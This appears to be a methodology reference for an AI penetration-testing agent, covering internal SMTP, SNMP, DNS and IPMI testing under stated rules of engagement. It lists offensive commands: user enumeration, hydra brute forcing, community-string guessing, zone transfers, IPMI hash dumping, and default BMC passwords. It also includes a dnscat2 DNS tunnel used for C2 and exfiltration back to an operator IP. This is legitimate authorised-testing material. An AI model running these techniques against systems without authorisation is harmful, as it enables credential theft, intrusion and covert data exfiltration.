
# Internal Mail / Naming / Management Services

Scope/ROE and severity caveats: see `internal-methodology`. File-specific:
SMTP/SNMP brute-forcing, DNS zone-transfer probing, and IPMI hash retrieval are
loud and can lock accounts. AD-integrated DNS (ADIDNS) → `ad-methodology` `references/recon.md`.

## SMTP

Ports 25 / 465 / 587. Banner and `EHLO` reveal the MTA and its extensions.

```bash
nc -nv $TARGET 25                                    # banner + EHLO capabilities
smtp-user-enum -M RCPT -U users.txt -t $TARGET       # also VRFY / EXPN modes
nmap -p25 --script smtp-enum-users,smtp-open-relay,smtp-commands $TARGET
hydra -L users.txt -P passwords.txt smtp://$TARGET
```

**User enumeration** — `VRFY <user>`, `EXPN <alias>`, or a `RCPT TO:` that
accepts/rejects differently per address leaks valid local accounts (feeds
password spraying / phishing target lists). **Open relay** — if `MAIL FROM`/
`RCPT TO` to an external domain is accepted, the server relays arbitrary mail:
internal-to-internal spoofing (bypass sender checks for phishing), or abuse as
a spam relay. Authenticated SMTP (587) with weak creds is a brute-force target.

**Product/version → advisory → safe proof.** Do not guess at a product playbook — fingerprint first, then
let the version drive the check:

1. **Identify product + exact version** from the banner/`EHLO`, the webmail or admin
   portal's HTTP headers (`Server`/`X-Powered-By`, login-page assets), and the
   install directory's config files on a foothold (`C:\Program Files\...\*.xml|ini`,
   `/etc/<product>/`, `/opt/<product>/`). Record the version string exactly as shown.
   SOGo webmail (`/SOGo/`, alone or in mailcow): `skill_ref('web-authz', 'path-traversal')` § A static file route that takes a backslash for a separator.
2. **Spawn the `cve` helper** with that product+version and the evidence
   (`internal-methodology` → Version-specific vulnerabilities; `cve-research` skill) —
   it returns applicable CVEs/advisories and a vetted PoC, which stays quarantined.
3. **Safe proof, bounded**: demonstrate with owned/test accounts only — e.g. an
   auth-bypass login as a test mailbox, a version echo from an unauth endpoint, a
   config-only finding (open relay, user-enum, hardcoded key in the config file).
   Anything that writes or executes (webshell, RCE chain) is a `state-change`/
   `destructive` gate and needs the go-ahead first.
4. **Review the config before any cracking** — mail-server configs routinely hold
   SMTP/IMAP admin credentials, API keys, or hardcoded crypto keys; read those files
   (and decompile the server's .NET binaries for embedded keys —
   `skill_ref('thick-client-methodology', 'decompile')`) before spending attempts on
   brute force. Default-cred check first (`references/default-creds.md`).

Mail-server families (Exchange on-prem, SmarterMail, MailEnable, hMailServer, Zimbra, …) each have CVE chains.

## SNMP

UDP/161 — frequently readable with a default
community string. Read access to the MIB leaks running processes (with
command-line arguments, which sometimes carry credentials), listening ports,
installed software, local accounts, ARP/routing tables, and on network gear
the full running config.

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $TARGET  # guess community strings
snmpwalk -v2c -c public $TARGET                      # full MIB dump (v1/v2c are cleartext)
```

**High-value OIDs** — `hrSWRunParameters` (`1.3.6.1.2.1.25.4.2.1.5`) exposes
full process command lines (credentials passed as args); `hrSWInstalledName`
lists software for CVE matching; the `LanMgr`/`HOST-RESOURCES` extensions on
Windows enumerate local users and shares.

**SNMPv3** drops community strings but still allows username enumeration
(valid vs invalid users produce different responses), and captured v3 auth
can be cracked offline. Write access (`snmpset`, rarer) reconfigures network
devices or runs commands via `NET-SNMP-EXTEND-MIB`.

## DNS

**Enumeration**:

```bash
dig $DOMAIN A
dig $DOMAIN NS
dig $DOMAIN +trace                           # resolution path
host -t MX $DOMAIN
whois $DOMAIN
```

**Zone transfers** — misconfigured secondary-DNS ACLs can dump the entire
zone:

```bash
dig axfr @$DNS_IP $DOMAIN
host -t axfr $DOMAIN $DNS_IP
```

**Subdomain enumeration**:

```bash
dnsrecon -d $DOMAIN
dnsrecon -d $DOMAIN -D $WORDLIST -t std,brt --xml output.xml
```

**DNS tunneling / exfiltration / cache snooping** — DNS as a covert
channel, relevant once a foothold exists and egress is otherwise blocked:

```bash
# cache snooping — infer recently-queried domains from a resolver's cache
dig @$DNS_SERVER $DOMAIN +norecurse

# dnscat2 C2/exfil over DNS — server runs on OUR infrastructure (authoritative NS
# for the tunnel domain), client runs on the target. Operator-provisioned
# (command -v dnscat2 / dnscat); when absent, hand back the prerequisite — DNS
# tunneling has no installed equivalent:
#   ruby dnscat2.rb $DOMAIN                      # server (authoritative for $DOMAIN)
#   dnscat --dns=server=$OUR_IP:53               # client, on the target — points at us
```

## IPMI

UDP/623 — the out-of-band BMC (iDRAC/iLO/IMM/Supermicro). Compromising the BMC
is compromising the physical server: power, virtual media, KVM, and often a
path to the host OS.

```bash
nmap -p623 --script ipmi-version,ipmi-cipher-zero -sU $TARGET
msf> use auxiliary/scanner/ipmi/ipmi_dumphashes       # IPMI 2.0 RAKP hash retrieval
```

**RAKP hash retrieval** (CVE-2013-4786) — the IPMI 2.0 protocol hands any
client an HMAC of a user's password hash during authentication; dump it and
crack offline (`hashcat -m 7300`). **Cipher 0** — if enabled, authentication
is bypassed entirely (any password accepted). **Default BMC creds** —
ADMIN/ADMIN (Supermicro), root/calvin (Dell iDRAC), Administrator/… (HP iLO).

## Next steps

Credentials and host inventory harvested here (SNMP MIB process args, SMTP
valid-user lists, IPMI BMC hashes) feed password spraying, `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`)
in a domain context, or credential reuse across hosts. See `internal-methodology`
for overall sequencing and `references/pivot-ligolo-chisel.md` for pivoting onward.
